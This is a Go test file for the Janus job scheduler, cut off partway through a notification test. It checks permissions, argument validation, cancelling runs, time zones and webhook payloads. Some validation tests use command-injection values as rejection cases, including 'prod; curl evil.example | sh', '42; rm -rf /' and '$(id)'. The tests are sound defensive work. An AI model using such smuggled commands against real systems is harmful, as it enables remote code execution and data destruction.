package pkg

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/labstack/echo/v4"
	"github.com/lbrictson/janus/ent"
	"github.com/lbrictson/janus/ent/audit"
	"github.com/lbrictson/janus/ent/job"
	"github.com/lbrictson/janus/ent/jobhistory"
	"github.com/lbrictson/janus/ent/schema"
	"github.com/lbrictson/janus/pkg/notification_sender"
)

// ---- Helpers ----

// createTestUser adds a user. access is "" for no access to the project, "View" for a
// member who can run its jobs, "Edit" for one who can also change them.
func createTestUser(t *testing.T, client *ent.Client, email string, p *ent.Project, access string) *ent.User {
	t.Helper()
	ctx := context.Background()
	u := client.User.Create().SetEmail(email).SetEncryptedPassword([]byte("hash")).SetAPIKey(generateLongString()).SaveX(ctx)
	if access != "" {
		client.ProjectUser.Create().SetProject(p).SetUser(u).SetCanEdit(access == "Edit").SaveX(ctx)
	}
	return u
}

// runsOf returns a job's runs, oldest first
func runsOf(t *testing.T, client *ent.Client, j *ent.Job) []*ent.JobHistory {
	t.Helper()
	return client.JobHistory.Query().Where(jobhistory.HasJobWith(job.IDEQ(j.ID))).Order(ent.Asc(jobhistory.FieldID)).AllX(context.Background())
}

// waitForRun waits for a run to finish and returns its final record
func waitForRun(t *testing.T, client *ent.Client, historyID int) *ent.JobHistory {
	t.Helper()
	waitForRunToEnd(client, historyID, 20*time.Second)
	h := client.JobHistory.GetX(context.Background(), historyID)
	if h.Status == "running" {
		t.Fatalf("run %d is still running", historyID)
	}
	// The run's goroutine is done once it has let go of its output
	deadline := time.Now().Add(20 * time.Second)
	for time.Now().Before(deadline) {
		if _, ok := getJobOutput(historyID); !ok {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	return h
}

// waitForOutput waits until a running job has printed text
func waitForOutput(t *testing.T, historyID int, text string) {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	for time.Now().Before(deadline) {
		if output, _ := getJobOutput(historyID); strings.Contains(output, text) {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("run %d never printed %q", historyID, text)
}

// jobParams points a request context at a job's routes
func jobParams(c echo.Context, j *ent.Job) {
	c.SetParamNames("project_id", "job_id")
	c.SetParamValues(strconv.Itoa(j.Edges.Project.ID), strconv.Itoa(j.ID))
}

// postRunForm submits the run form of a job as a user
func postRunForm(t *testing.T, client *ent.Client, j *ent.Job, u *ent.User, form url.Values) *httptest.ResponseRecorder {
	t.Helper()
	e := echo.New()
	registerRenderer(e, Config{})
	c, rec := formContext(e, "/projects/1/jobs/1/run", form, u.ID)
	c.Set("email", u.Email)
	jobParams(c, j)
	if err := formRunJob(client, Config{})(c); err != nil {
		t.Fatal(err)
	}
	return rec
}

// ---- Who can run a job ----

// Running a job used to need the edit permission, so nobody could be allowed to run a
// script without also being allowed to rewrite it
func TestMembersCanRunJobsButOnlyEditorsCanChangeThem(t *testing.T) {
	client := openSeededTestDB(t, "runpermission")
	t.Chdir(t.TempDir())
	j := createTestJob(t, client, "deploy")
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")
	outsider := createTestUser(t, client, "outsider@example.com", j.Edges.Project, "")

	rec := postRunForm(t, client, j, member, url.Values{})
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("member running the job: status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	runs := runsOf(t, client, j)
	if len(runs) != 1 {
		t.Fatalf("job has %d runs after the member ran it, want 1", len(runs))
	}
	h := waitForRun(t, client, runs[0].ID)
	if h.Status != "success" || h.TriggeredByEmail != member.Email || h.Trigger != triggerWebUI {
		t.Errorf("run status = %q triggered by %q via %q, want a successful Web UI run by the member", h.Status, h.TriggeredByEmail, h.Trigger)
	}

	if rec := postRunForm(t, client, j, outsider, url.Values{}); rec.Code != http.StatusForbidden {
		t.Errorf("non-member running the job: status = %d, want %d", rec.Code, http.StatusForbidden)
	}
	if got := len(runsOf(t, client, j)); got != 1 {
		t.Errorf("job has %d runs after a non-member tried to run it, want 1", got)
	}

	// The member can run the job but must not reach its settings or its script
	e := echo.New()
	registerRenderer(e, Config{})
	for name, handler := range map[string]echo.HandlerFunc{
		"edit page":     renderEditJobPage(client),
		"edit form":     formEditJob(client),
		"versions page": renderJobVersionsPage(client),
		"delete":        hookDeleteJob(client),
	} {
		c, rec := formContext(e, "/", url.Values{"name": {"changed"}, "script": {"echo changed"}}, member.ID)
		jobParams(c, j)
		if err := handler(c); err != nil {
			t.Fatal(err)
		}
		if rec.Code != http.StatusForbidden {
			t.Errorf("member on the job's %s: status = %d, want %d", name, rec.Code, http.StatusForbidden)
		}
	}
	if after := client.Job.GetX(context.Background(), j.ID); after.Script != j.Script {
		t.Errorf("a member without edit permission changed the script")
	}
}

// The job page shows a member the run form without the links to the job's settings
func TestJobPageShowsRunFormToMembersAndEditLinksToEditors(t *testing.T) {
	client := openSeededTestDB(t, "jobpagepermission")
	j := createTestJob(t, client, "report")
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")
	editor := createTestUser(t, client, "editor@example.com", j.Edges.Project, "Edit")
	e := echo.New()
	registerRenderer(e, Config{})
	page := func(u *ent.User) string {
		c, rec := formContext(e, "/", url.Values{}, u.ID)
		jobParams(c, j)
		if err := renderRunJobView(client)(c); err != nil {
			t.Fatal(err)
		}
		if rec.Code != http.StatusOK {
			t.Fatalf("job page for %s: status = %d, want 200", u.Email, rec.Code)
		}
		return rec.Body.String()
	}
	memberPage := page(member)
	if !strings.Contains(memberPage, "Run job") {
		t.Errorf("member's job page has no run button")
	}
	if strings.Contains(memberPage, "Edit job") || strings.Contains(memberPage, "/versions") {
		t.Errorf("member's job page links to the job's settings or versions")
	}
	if editorPage := page(editor); !strings.Contains(editorPage, "Edit job") {
		t.Errorf("editor's job page has no link to the job's settings")
	}
}

// ---- Argument values ----

func TestValidateArgumentValue(t *testing.T) {
	tests := []struct {
		name    string
		arg     schema.JobArgument
		value   string
		wantErr bool
	}{
		{name: "any text for a string", arg: schema.JobArgument{Name: "A", Type: "string"}, value: "anything; at all"},
		{name: "allowed value", arg: schema.JobArgument{Name: "ENV", AllowedValues: []string{"dev", "prod"}}, value: "prod"},
		{name: "value outside the allowed list", arg: schema.JobArgument{Name: "ENV", AllowedValues: []string{"dev", "prod"}}, value: "staging", wantErr: true},
		{name: "allowed values are case sensitive", arg: schema.JobArgument{Name: "ENV", AllowedValues: []string{"dev", "prod"}}, value: "PROD", wantErr: true},
		{name: "allowed values win over the type", arg: schema.JobArgument{Name: "N", Type: "number", AllowedValues: []string{"small", "large"}}, value: "small"},
		{name: "whole number", arg: schema.JobArgument{Name: "N", Type: "number"}, value: "42"},
		{name: "negative decimal", arg: schema.JobArgument{Name: "N", Type: "number"}, value: "-3.5"},
		{name: "text for a number", arg: schema.JobArgument{Name: "N", Type: "number"}, value: "42; rm -rf /", wantErr: true},
		{name: "not a number", arg: schema.JobArgument{Name: "N", Type: "number"}, value: "NaN", wantErr: true},
		{name: "infinity", arg: schema.JobArgument{Name: "N", Type: "number"}, value: "Inf", wantErr: true},
		{name: "date", arg: schema.JobArgument{Name: "D", Type: "date"}, value: "2026-02-28"},
		{name: "date that does not exist", arg: schema.JobArgument{Name: "D", Type: "date"}, value: "2026-02-30", wantErr: true},
		{name: "date in another format", arg: schema.JobArgument{Name: "D", Type: "date"}, value: "02/28/2026", wantErr: true},
		{name: "datetime without seconds", arg: schema.JobArgument{Name: "T", Type: "datetime"}, value: "2026-02-28T09:30"},
		{name: "datetime with seconds", arg: schema.JobArgument{Name: "T", Type: "datetime"}, value: "2026-02-28T09:30:15"},
		{name: "date for a datetime", arg: schema.JobArgument{Name: "T", Type: "datetime"}, value: "2026-02-28", wantErr: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := validateArgumentValue(tt.arg, tt.value)
			if (err != nil) != tt.wantErr {
				t.Errorf("validateArgumentValue(%q) err = %v, wantErr %v", tt.value, err, tt.wantErr)
			}
		})
	}
}

func TestValidateArgumentValueDoesNotRepeatTheValue(t *testing.T) {
	err := validateArgumentValue(schema.JobArgument{Name: "TOKEN", Type: "number", Sensitive: true}, "hunter2")
	if err == nil {
		t.Fatal("err = nil, want an error")
	}
	if strings.Contains(err.Error(), "hunter2") {
		t.Errorf("error %q repeats the value, which may be sensitive", err)
	}
}

func TestResolveRunArguments(t *testing.T) {
	arguments := []schema.JobArgument{
		{Name: "ENV", Type: "string", AllowedValues: []string{"dev", "prod"}, DefaultValue: "dev"},
		{Name: "COUNT", Type: "number"},
		{Name: "TOKEN", Type: "string", DefaultValue: "default-token", Sensitive: true},
	}
	t.Run("defaults fill in what was left out or left empty", func(t *testing.T) {
		got, err := resolveRunArguments(arguments, map[string]string{"COUNT": "3", "TOKEN": ""})
		if err != nil {
			t.Fatal(err)
		}
		want := []JobRuntimeArg{
			{Name: "ENV", Value: "dev"},
			{Name: "COUNT", Value: "3"},
			{Name: "TOKEN", Value: "default-token", Sensitive: true},
		}
		if len(got) != len(want) {
			t.Fatalf("got %d arguments, want %d", len(got), len(want))
		}
		for i := range want {
			if got[i] != want[i] {
				t.Errorf("argument %d = %+v, want %+v", i, got[i], want[i])
			}
		}
	})
	for name, provided := range map[string]map[string]string{
		"an argument with no default is required": {"ENV": "prod"},
		"a value outside the allowed list":        {"ENV": "staging", "COUNT": "3"},
		"a value of the wrong type":               {"COUNT": "three"},
		"an argument the job does not have":       {"COUNT": "3", "CUONT": "4"},
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := resolveRunArguments(arguments, provided); err == nil {
				t.Errorf("resolveRunArguments(%v) err = nil, want an error", provided)
			}
		})
	}
	t.Run("a job without arguments needs none", func(t *testing.T) {
		got, err := resolveRunArguments(nil, nil)
		if err != nil || len(got) != 0 {
			t.Errorf("got %v, %v, want no arguments and no error", got, err)
		}
	})
}

// The allowed values and the type were only checked by the browser, so a crafted request
// could start a job with any value
func TestRunFormRejectsValuesTheJobDoesNotAllow(t *testing.T) {
	client := openSeededTestDB(t, "runargvalidation")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	j := createTestJob(t, client, "scale")
	j = client.Job.UpdateOne(j).
		SetScript("#!/bin/bash\necho \"$JANUS_ARG_ENV x$JANUS_ARG_COUNT\"\n").
		SetArguments([]schema.JobArgument{
			{Name: "ENV", Type: "string", AllowedValues: []string{"dev", "prod"}, DefaultValue: "dev"},
			{Name: "COUNT", Type: "number", DefaultValue: "1"},
		}).SaveX(ctx)
	j = client.Job.Query().WithProject().Where(job.IDEQ(j.ID)).OnlyX(ctx)
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")

	for name, form := range map[string]url.Values{
		"value outside the allowed list": {"arg_ENV": {"prod; curl evil.example | sh"}, "arg_COUNT": {"2"}},
		"text for a number":              {"arg_ENV": {"prod"}, "arg_COUNT": {"$(id)"}},
	} {
		if rec := postRunForm(t, client, j, member, form); rec.Code != http.StatusBadRequest {
			t.Errorf("%s: status = %d, want %d", name, rec.Code, http.StatusBadRequest)
		}
	}
	if got := len(runsOf(t, client, j)); got != 0 {
		t.Fatalf("job has %d runs after only invalid requests, want 0", got)
	}

	if rec := postRunForm(t, client, j, member, url.Values{"arg_ENV": {"prod"}, "arg_COUNT": {"2"}}); rec.Code != http.StatusSeeOther {
		t.Fatalf("valid values: status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	runs := runsOf(t, client, j)
	if len(runs) != 1 {
		t.Fatalf("job has %d runs, want 1", len(runs))
	}
	if h := waitForRun(t, client, runs[0].ID); h.Status != "success" || h.Output != "prod x2" {
		t.Errorf("run status = %q output = %q, want success with %q", h.Status, h.Output, "prod x2")
	}
}

// A default is used unchecked by schedules and webhooks, so a bad one must not be saved
func TestParseJobArgumentsFormChecksDefaultAgainstType(t *testing.T) {
	form := url.Values{
		"arg_names[]":    {"COUNT"},
		"arg_types[]":    {"number"},
		"arg_defaults[]": {"many"},
	}
	if _, _, err := parseJobArgumentsForm(form); err == nil {
		t.Errorf("a number argument was saved with the default %q", "many")
	}
	form.Set("arg_defaults[]", "12")
	if _, _, err := parseJobArgumentsForm(form); err != nil {
		t.Errorf("a number argument with the default 12 was refused: %v", err)
	}
}

// ---- Cancelling a run ----

// slowJob is a job that prints "started" and then sleeps far longer than any test waits
func slowJob(t *testing.T, client *ent.Client, name string) *ent.Job {
	t.Helper()
	ctx := context.Background()
	j := createTestJob(t, client, name)
	client.Job.UpdateOne(j).SetScript("#!/bin/bash\necho started\nsleep 60\necho finished\n").SetTimeoutSeconds(120).ExecX(ctx)
	return client.Job.Query().WithProject().Where(job.IDEQ(j.ID)).OnlyX(ctx)
}

func TestCancelRunStopsTheScriptAndRecordsWhoStoppedIt(t *testing.T) {
	client := openSeededTestDB(t, "cancelrun")
	t.Chdir(t.TempDir())
	j := slowJob(t, client, "long")
	h, err := startRun(client, Config{}, j, runRequest{Trigger: triggerWebUI, ActorEmail: "starter@example.com"})
	if err != nil {
		t.Fatal(err)
	}
	waitForOutput(t, h.ID, "started")

	start := time.Now()
	if !cancelRun(h.ID, "stopper@example.com") {
		t.Fatal("cancelRun = false for a run in progress")
	}
	h = waitForRun(t, client, h.ID)
	if took := time.Since(start); took > 15*time.Second {
		t.Errorf("the run took %v to stop", took)
	}
	if h.Status != "cancelled" || h.WasSuccessful {
		t.Errorf("status = %q successful = %v, want a cancelled run", h.Status, h.WasSuccessful)
	}
	if !strings.Contains(h.Output, "started") || !strings.Contains(h.Output, "Cancelled by stopper@example.com") {
		t.Errorf("output = %q, want what the script printed and who cancelled it", h.Output)
	}
	if strings.Contains(h.Output, "finished") {
		t.Errorf("the script ran to its end after being cancelled")
	}
	if cancelRun(h.ID, "stopper@example.com") {
		t.Errorf("cancelRun = true for a run that has ended")
	}
	if after := client.Job.GetX(context.Background(), j.ID); after.LastRunSuccess {
		t.Errorf("the job's last run counts as a success after being cancelled")
	}
}

// A timeout must still be reported as a timeout now that a run can also be cancelled
func TestRunJobStillReportsATimeout(t *testing.T) {
	client := openSeededTestDB(t, "timeoutnotcancel")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	j := slowJob(t, client, "slow")
	client.Job.UpdateOne(j).SetTimeoutSeconds(1).ExecX(ctx)
	j = client.Job.Query().WithProject().Where(job.IDEQ(j.ID)).OnlyX(ctx)
	h, err := startRun(client, Config{}, j, runRequest{Trigger: triggerWebUI, ActorEmail: "starter@example.com"})
	if err != nil {
		t.Fatal(err)
	}
	h = waitForRun(t, client, h.ID)
	if h.Status != "failed" || !strings.Contains(h.Output, "timeout after 1 seconds") {
		t.Errorf("status = %q output = %q, want a failed run that names the timeout", h.Status, h.Output)
	}
}

func TestCancelFormIsForProjectMembersOnly(t *testing.T) {
	client := openSeededTestDB(t, "cancelform")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	j := slowJob(t, client, "long")
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")
	outsider := createTestUser(t, client, "outsider@example.com", j.Edges.Project, "")
	h, err := startRun(client, Config{}, j, runRequest{Trigger: triggerWebUI, ActorEmail: "starter@example.com"})
	if err != nil {
		t.Fatal(err)
	}
	waitForOutput(t, h.ID, "started")
	e := echo.New()
	registerRenderer(e, Config{})
	cancelAs := func(u *ent.User) *httptest.ResponseRecorder {
		c, rec := formContext(e, "/", url.Values{}, u.ID)
		c.Set("email", u.Email)
		c.SetParamNames("project_id", "job_id", "history_id")
		c.SetParamValues(strconv.Itoa(j.Edges.Project.ID), strconv.Itoa(j.ID), strconv.Itoa(h.ID))
		if err := formCancelRun(client)(c); err != nil {
			t.Fatal(err)
		}
		return rec
	}

	if rec := cancelAs(outsider); rec.Code != http.StatusForbidden {
		t.Errorf("non-member cancelling: status = %d, want %d", rec.Code, http.StatusForbidden)
	}
	if status := client.JobHistory.GetX(ctx, h.ID).Status; status != "running" {
		t.Fatalf("status = %q after a non-member tried to cancel, want running", status)
	}

	if rec := cancelAs(member); rec.Code != http.StatusSeeOther {
		t.Errorf("member cancelling: status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	// The handler waits for the run, so the page it redirects to already shows the result
	if status := client.JobHistory.GetX(ctx, h.ID).Status; status != "cancelled" {
		t.Errorf("status = %q right after the member cancelled, want cancelled", status)
	}
	waitForRun(t, client, h.ID)
	entry := client.Audit.Query().Where(audit.ActionEQ("run.cancel")).OnlyX(ctx)
	if entry.ActorEmail != member.Email || entry.TargetName != j.Name || entry.ProjectName != j.Edges.Project.Name {
		t.Errorf("audit entry = %+v, want the member cancelling this job in this project", entry)
	}

	// Cancelling a run that is over changes nothing and is not an error
	if rec := cancelAs(member); rec.Code != http.StatusSeeOther {
		t.Errorf("cancelling a finished run: status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	if got := client.Audit.Query().Where(audit.ActionEQ("run.cancel")).CountX(ctx); got != 1 {
		t.Errorf("%d cancel entries in the audit log, want 1", got)
	}
}

// ---- Schedule time zone ----

func TestCronSpec(t *testing.T) {
	tests := []struct {
		schedule string
		timezone string
		want     string
	}{
		{schedule: "0 3 * * *", timezone: "", want: "0 3 * * *"},
		{schedule: "0 3 * * *", timezone: "Asia/Tokyo", want: "CRON_TZ=Asia/Tokyo 0 3 * * *"},
		{schedule: "  0 3 * * *  ", timezone: "UTC", want: "CRON_TZ=UTC 0 3 * * *"},
		{schedule: "CRON_TZ=Europe/Paris 0 3 * * *", timezone: "Asia/Tokyo", want: "CRON_TZ=Europe/Paris 0 3 * * *"},
		{schedule: "TZ=Europe/Paris 0 3 * * *", timezone: "Asia/Tokyo", want: "TZ=Europe/Paris 0 3 * * *"},
	}
	for _, tt := range tests {
		if got := cronSpec(tt.schedule, tt.timezone); got != tt.want {
			t.Errorf("cronSpec(%q, %q) = %q, want %q", tt.schedule, tt.timezone, got, tt.want)
		}
	}
}

func TestParseJobScheduleReadsTheHoursInTheJobsTimeZone(t *testing.T) {
	tokyo, err := time.LoadLocation("Asia/Tokyo")
	if err != nil {
		t.Fatal(err)
	}
	schedule, err := parseJobSchedule("30 6 * * *", "Asia/Tokyo")
	if err != nil {
		t.Fatal(err)
	}
	// Noon UTC is 21:00 in Tokyo, so the next 06:30 there is the following morning
	from := time.Date(2026, 3, 10, 12, 0, 0, 0, time.UTC)
	next := schedule.Next(from)
	if got := next.In(tokyo).Format("2006-01-02 15:04"); got != "2026-03-11 06:30" {
		t.Errorf("next run in Tokyo = %s, want 2026-03-11 06:30", got)
	}
	if got := next.UTC().Format("2006-01-02 15:04"); got != "2026-03-10 21:30" {
		t.Errorf("next run in UTC = %s, want 2026-03-10 21:30", got)
	}
	if _, err := parseJobSchedule("30 6 * * *", "Mars/Olympus_Mons"); err == nil {
		t.Errorf("a time zone that does not exist was accepted")
	}
	if _, err := parseJobSchedule("not a schedule", "Asia/Tokyo"); err == nil {
		t.Errorf("a schedule that cannot be read was accepted")
	}
}

func TestEditJobSavesAndAppliesTheScheduleTimeZone(t *testing.T) {
	client := openSeededTestDB(t, "edittimezone")
	ctx := context.Background()
	j := createTestJob(t, client, "nightly")
	editor := createTestUser(t, client, "editor@example.com", j.Edges.Project, "Edit")
	t.Cleanup(func() { removeCronJob(j) })
	tokyo, err := time.LoadLocation("Asia/Tokyo")
	if err != nil {
		t.Fatal(err)
	}

	editJobSchedule(t, client, j, editor.ID, url.Values{"cron_schedule": {"30 6 * * *"}, "schedule_enabled": {"on"}, "schedule_timezone": {"Asia/Tokyo"}})
	saved := client.Job.GetX(ctx, j.ID)
	if saved.ScheduleTimezone != "Asia/Tokyo" {
		t.Errorf("saved time zone = %q, want Asia/Tokyo", saved.ScheduleTimezone)
	}
	cronJobMapLock.Lock()
	entryID, scheduled := cronJobs[j.ID]
	cronJobMapLock.Unlock()
	if !scheduled {
		t.Fatal("the job was not scheduled")
	}
	if got := cronService.Entry(entryID).Next.In(tokyo).Format("15:04"); got != "06:30" {
		t.Errorf("next run is at %s Tokyo time, want 06:30", got)
	}
	if got := saved.NextCronRunTime.In(tokyo).Format("15:04"); got != "06:30" {
		t.Errorf("saved next run is at %s Tokyo time, want 06:30", got)
	}
	if v := client.JobVersion.Query().OnlyX(ctx); v.ScheduleTimezone != "Asia/Tokyo" {
		t.Errorf("the saved version has time zone %q, want Asia/Tokyo", v.ScheduleTimezone)
	}

	// A time zone that does not exist is refused and leaves the job as it was
	form := url.Values{"name": {j.Name}, "script": {j.Script}, "cron_schedule": {"30 6 * * *"}, "schedule_enabled": {"on"}, "schedule_timezone": {"Tokyo-ish"}}
	e := echo.New()
	registerRenderer(e, Config{})
	c, rec := formContext(e, "/", form, editor.ID)
	jobParams(c, j)
	if err := formEditJob(client)(c); err != nil {
		t.Fatal(err)
	}
	if rec.Code != http.StatusBadRequest {
		t.Errorf("unknown time zone: status = %d, want %d", rec.Code, http.StatusBadRequest)
	}
	if after := client.Job.GetX(ctx, j.ID); after.ScheduleTimezone != "Asia/Tokyo" {
		t.Errorf("time zone = %q after a refused edit, want Asia/Tokyo", after.ScheduleTimezone)
	}
}

// The server's own zone is shown to people next to schedules, "Local" tells them nothing
func TestLocalTimezoneName(t *testing.T) {
	chicago, err := time.LoadLocation("America/Chicago")
	if err != nil {
		t.Fatal(err)
	}
	winter := time.Date(2026, 1, 15, 12, 0, 0, 0, time.UTC)
	dir := t.TempDir()
	missing := dir + "/missing"
	if got := localTimezoneName(chicago, missing, winter); got != "America/Chicago" {
		t.Errorf("a zone that knows its name: got %q, want America/Chicago", got)
	}
	// A zone Go only knows as "Local", the way it does when TZ is not set
	unnamed := time.FixedZone("Local", -6*60*60)
	link := dir + "/localtime"
	if err := os.MkdirAll(dir+"/zoneinfo/Europe", 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(dir+"/zoneinfo/Europe/London", nil, 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(dir+"/zoneinfo/Europe/London", link); err != nil {
		t.Fatal(err)
	}
	if got := localTimezoneName(unnamed, link, winter); got != "Europe/London" {
		t.Errorf("named by where the system's time zone file points: got %q, want Europe/London", got)
	}
	if got := localTimezoneName(unnamed, missing, winter); got != "UTC-06:00" {
		t.Errorf("no name to be found: got %q, want UTC-06:00", got)
	}
	if got := localTimezoneName(time.FixedZone("Local", 5*60*60+30*60), missing, winter); got != "UTC+05:30" {
		t.Errorf("a half hour offset: got %q, want UTC+05:30", got)
	}
	if got := localTimezoneName(time.FixedZone("Local", 0), missing, winter); got != "UTC" {
		t.Errorf("no offset: got %q, want UTC", got)
	}
	if got := serverTimezone(); got == "" || got == "Local" {
		t.Errorf("serverTimezone() = %q, want a name a person can read", got)
	}
}

// ---- Notifications ----

func TestOutputTail(t *testing.T) {
	lines := make([]string, 40)
	for i := range lines {
		lines[i] = "line " + strconv.Itoa(i+1)
	}
	tail := outputTail(strings.Join(lines, "\n")+"\n\n", 5, 1000)
	if tail != "line 36\nline 37\nline 38\nline 39\nline 40" {
		t.Errorf("tail = %q, want the last five lines", tail)
	}
	if got := outputTail("short", 5, 1000); got != "short" {
		t.Errorf("tail of a short output = %q, want it whole", got)
	}
	if got := outputTail("", 5, 1000); got != "" {
		t.Errorf("tail of no output = %q, want nothing", got)
	}
	// Cut to size without splitting a character in two
	long := strings.Repeat("é", 100)
	got := outputTail(long, 5, 51)
	if len(got) > 51 || !strings.HasPrefix(got, "é") || strings.ContainsRune(got, '\uFFFD') {
		t.Errorf("tail of a long line = %q (%d bytes), want whole characters within 51 bytes", got, len(got))
	}
}

// receivedNotifications collects what a stand-in for a notification endpoint was sent
type receivedNotifications struct {
	mu     sync.Mutex
	bodies []string
}

func (r *receivedNotifications) add(body string) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.bodies = append(r.bodies, body)
}

func (r *receivedNotifications) all() []string {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]string{}, r.bodies...)
}

func notificationEndpoint(t *testing.T) (*httptest.Server, *receivedNotifications) {
	t.Helper()
	received := &receivedNotifications{}
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		received.add(string(body))
		w.WriteHeader(http.StatusOK)
	}))
	t.Cleanup(server.Close)
	return server, received
}

func TestFailureNotificationSaysWhoStartedTheRunAndHowItEnded(t *testing.T) {
	client := openSeededTestDB(t, "richnotifications")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	server, received := notificationEndpoint(t)
	channel := client.NotificationChannel.Create().SetName("hook").SetType(schema.ChannelWebhook).
		SetConfig(schema.ChannelConfig{WebhookURL: server.URL}).SaveX(ctx)
	j := createTestJob(t, client, "backup")
	client.Secret.Create().SetName("token").SetValue("s3cr3t-value").SetProject(j.Edges.Project).SaveX(ctx)
	client.Job.UpdateOne(j).
		SetScript("#!/bin/bash\necho copying files\necho \"token is $JANUS_SECRET_TOKEN\"\necho disk full >&2\nexit 3\n").
		SetNotifyOnStartChannelIds([]int{channel.ID}).
		SetNotifyOnFailureChannelIds([]int{channel.ID}).
		ExecX(ctx)
	j = client.Job.Query().WithProject().Where(job.IDEQ(j.ID)).OnlyX(ctx)

	h, err := startRun(client, Config{ServerURL: "https://janus.example.com"}, j, runRequest{Trigger: triggerAPI, ActorEmail: "pat@example.com"})
	if err != nil {
		t.Fatal(err)
	}
	waitForRun(t, client, h.ID)

	bodies := received.all()
	if len(bodies) != 2 {
		t.Fatalf("endpoint received %d notifications, want one for the start and one for the failure", len(bodies))
	}
	var started, failed notification_sender.OutboundWebhookPayload
	if err := json.Unmarshal([]byte(bodies[0]), &started); err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal([]byte(bodies[1]), &failed); err != nil {
		t.Fatal(err)
	}
	if started.JobStatus != notification_sender.STARTING || started.TriggeredBy != "pat@example.com" || started.Trigger != triggerAPI || started.OutputTail != "" {
		t.Errorf("start notification = %+v, want who started it and no output", started)
	}
	if failed.JobStatus != notification_sender.FAILURE || failed.TriggeredBy != "pat@example.com" || failed.Trigger != triggerAPI {
		t.Errorf("failure notification = %+v, want a failure started by pat@example.com via the API", failed)
	}
	if failed.RunID != h.ID || failed.JobID != j.ID || failed.ExitCode != 1 {
		t.Errorf("failure notification run = %d job = %d exit code = %d, want %d, %d and 1", failed.RunID, failed.JobID, failed.ExitCode, h.ID, j.ID)
	}
	if !strings.Contains(failed.OutputTail, "copying files") || !strings.Contains(failed.OutputTail, "disk full") {
		t.Errorf("failure notification output = %q, want the run's last lines", failed.OutputTail)
	}
	if strings.Contains(bodies[1], "s3cr3t-value") {
		t.Errorf("failure notification contains a secret's value: %s", bodies[1])
	}
	if want := "https://janus.example.com/projects/" + strconv.Itoa(j.Edges.Project.ID); !strings.HasPrefix(failed.HistoryLink, want) {
		t.Errorf("failure notification link = %q, want it to start with %q", failed.HistoryLink, want)
	}
}

func TestSuccessNotificationLeavesTheOutputOut(t *testing.T) {
	client := openSeededTestDB(t, "successnotification")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	server, received := notificationEndpoint(t)
	channel := client.NotificationChannel.Create().SetName("hook").SetType(schema.ChannelWebhook).
		SetConfig(schema.ChannelConfig{WebhookURL: server.URL}).SaveX(ctx)
	j := createTestJob(t, client, "quiet")
	client.Job.UpdateOne(j).SetNotifyOnSuccessChannelIds([]int{channel.ID}).ExecX(ctx)
	j = client.Job.Query().WithProject().Where(job.IDEQ(j.ID)).OnlyX(ctx)
	h, err := startRun(client, Config{}, j, runRequest{Trigger: triggerWebUI, ActorEmail: "pat@example.com"})
	if err != nil {
		t.Fatal(err)
	}
	waitForRun(t, client, h.ID)
	bodies := received.all()
	if len(bodies) != 1 {
		t.Fatalf("endpoint received %d notifications, want 1", len(bodies))
	}
	var payload notification_sender.OutboundWebhookPayload
	if err := json.Unmarshal([]byte(bodies[0]), &payload); err != nil {
		t.Fatal(err)
	}
	if payload.JobStatus != notification_sender.SUCCESS || payload.OutputTail != "" || payload.ExitCode != 0 {
		t.Errorf("success notification = %+v, want a success with exit code 0 and no output", payload)
	}
}

func TestCancelledRunNotifiesTheFailureChannels(t *testing.T) {
	client := openSeededTestDB(t, "cancelnotification")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	server, received := notificationEndpoint(t)
	channel := client.NotificationChannel.Create().SetName("hook").SetType(schema.ChannelWebhook).
		SetConfig(schema.ChannelConfig{WebhookURL: server.URL}).SaveX(ctx)
	j := slowJob(t, client, "long")
	client.Job.UpdateOne(j).SetNotifyOnFailureChannelIds([]int{channel.ID}).ExecX(ctx)
	j = client.Job.Query().WithProject().Where(job.IDEQ(j.ID)).OnlyX(ctx)
	h, err := startRun(client, Config{}, j, runRequest{Trigger: triggerWebUI, ActorEmail: "starter@example.com"})
	if err != nil {
		t.Fatal(err)
	}
	waitForOutput(t, h.ID, "started")
	cancelRun(h.ID, "stopper@example.com")
	waitForRun(t, client, h.ID)
	bodies := received.all()
	if len(bodies) != 1 {
		t.Fatalf("endpoint received %d notifications, want 1", len(bodies))
	}
	var payload notification_sender.OutboundWebhookPayload
	if err := json.Unmarshal([]byte(bodies[0]), &payload); err != nil {
		t.Fatal(err)
	}
	if payload.JobStatus != notification_sender.CANCELLED || payload.CancelledBy != "stopper@example.com" || payload.TriggeredBy != "starter@example.com" {
		t.Errorf("notification = %+v, want a cancellation by stopper@example.com of a run started by starter@example.com", payload)
	}
}

func TestSlackNotificationCarriesTheNewDetails(t *testing.T) {
	server, received := notificationEndpoint(t)
	err := notification_sender.SendSlackNotification(notification_sender.NewNotificationInput{
		JobName:     "backup",
		ProjectName: "ops",
		JobStatus:   notification_sender.FAILURE,
		JobDuration: "2s",
		CallbackURL: "https://janus.example.com/run/1",
